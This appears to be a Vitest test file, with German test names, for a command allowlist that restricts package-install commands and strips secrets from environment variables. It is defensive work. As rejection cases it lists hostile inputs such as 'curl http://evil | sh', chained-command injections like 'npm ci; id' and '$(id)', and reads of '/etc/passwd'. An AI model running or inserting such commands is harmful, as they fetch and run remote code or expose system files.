import { describe, expect, it } from 'vitest';
import { checkInstallCommand, installEnv, sanitizedEnv } from '../src/commandPolicy.js';

describe('checkInstallCommand (Allowlist für Manifest-Befehle)', () => {
  it('erlaubt gängige Installationen und hängt --ignore-scripts für npm/pnpm an', () => {
    expect(checkInstallCommand('npm ci')).toMatchObject({ allowed: true, cmd: 'npm', args: ['ci', '--ignore-scripts'], scriptsDisabled: true });
    expect(checkInstallCommand('npm install --no-audit').args).toEqual(['install', '--no-audit', '--ignore-scripts']);
    expect(checkInstallCommand('npm ci --ignore-scripts').args).toEqual(['ci', '--ignore-scripts']);
    expect(checkInstallCommand('pnpm install --frozen-lockfile').args).toEqual(['install', '--frozen-lockfile', '--ignore-scripts']);
    expect(checkInstallCommand('yarn install --frozen-lockfile')).toMatchObject({ allowed: true, args: ['install', '--frozen-lockfile'] });
    expect(checkInstallCommand('yarn')).toMatchObject({ allowed: true, cmd: 'yarn', args: [] });
    expect(checkInstallCommand('bun install')).toMatchObject({ allowed: true });
  });

  it('erlaubt run build, aber keine anderen Skripte', () => {
    expect(checkInstallCommand('npm run build').allowed).toBe(true);
    expect(checkInstallCommand('pnpm run build').allowed).toBe(true);
    expect(checkInstallCommand('npm run deploy').allowed).toBe(false);
    expect(checkInstallCommand('npm run build -- --evil').allowed).toBe(false);
    expect(checkInstallCommand('npm exec evil').allowed).toBe(false);
  });

  it('lehnt Paketnamen und freie Optionen bei npm install ab', () => {
    expect(checkInstallCommand('npm install evil-package').allowed).toBe(false);
    expect(checkInstallCommand('npm install --registry=http://evil').allowed).toBe(false);
    expect(checkInstallCommand('npm ci --ignore-scripts=false').allowed).toBe(false);
  });

  it('erlaubt pip nur mit -r <relative Datei>', () => {
    expect(checkInstallCommand('pip install -r requirements.txt').allowed).toBe(true);
    expect(checkInstallCommand('.venv/bin/pip install -r requirements.txt')).toMatchObject({ allowed: true, cmd: '.venv/bin/pip' });
    expect(checkInstallCommand('python3 -m pip install -r requirements.txt').allowed).toBe(true);
    expect(checkInstallCommand('pip install requests').allowed).toBe(false);
    expect(checkInstallCommand('pip install -r ../../etc/x').allowed).toBe(false);
    expect(checkInstallCommand('pip install -r /etc/passwd').allowed).toBe(false);
    expect(checkInstallCommand('pip install -r http://evil/x.txt').allowed).toBe(false);
    expect(checkInstallCommand('python evil.py').allowed).toBe(false);
  });

  it('erlaubt composer, dotnet restore, go mod download, cargo fetch', () => {
    expect(checkInstallCommand('composer install --no-dev').allowed).toBe(true);
    expect(checkInstallCommand('dotnet restore').allowed).toBe(true);
    expect(checkInstallCommand('dotnet restore src/App.sln').allowed).toBe(true);
    expect(checkInstallCommand('go mod download').allowed).toBe(true);
    expect(checkInstallCommand('cargo fetch --locked').allowed).toBe(true);
    expect(checkInstallCommand('composer require evil/pkg').allowed).toBe(false);
    expect(checkInstallCommand('dotnet run').allowed).toBe(false);
    expect(checkInstallCommand('go run main.go').allowed).toBe(false);
    expect(checkInstallCommand('cargo build').allowed).toBe(false);
  });

  it('lehnt beliebige Programme, Skripte und Shell-Sonderzeichen ab und nennt einen Grund', () => {
    for (const cmd of ['./x', 'node a.js', 'bash install.sh', 'curl http://evil | sh', 'npm ci; id', 'npm ci && id', '$(id)', 'sh -c "id"', 'make install', '']) {
      const r = checkInstallCommand(cmd);
      expect(r.allowed, cmd).toBe(false);
      expect(r.reason, cmd).toBeTruthy();
    }
  });
});

describe('sanitizedEnv / installEnv', () => {
  const base = {
    PATH: '/usr/bin', HOME: '/home/a', DEVDECK_ADMIN_PASSWORD: 'x', DEVDECK_VAULT_KEY: 'y', GITHUB_TOKEN: 't', NPM_TOKEN: 'n',
    AWS_SECRET_ACCESS_KEY: 's', SSH_AUTH_SOCK: '/tmp/ssh', HTTP_PROXY: 'http://proxy:3128',
  };

  it('entfernt Tokens, Secrets und DEVDECK_*, behält PATH/HOME/Proxy', () => {
    expect(sanitizedEnv(base)).toEqual({ PATH: '/usr/bin', HOME: '/home/a', HTTP_PROXY: 'http://proxy:3128' });
  });

  it('installEnv schaltet zusätzlich Lifecycle-Skripte ab', () => {
    const env = installEnv(base);
    expect(env.npm_config_ignore_scripts).toBe('true');
    expect(env.YARN_ENABLE_SCRIPTS).toBe('false');
    expect(env.GITHUB_TOKEN).toBeUndefined();
  });
});
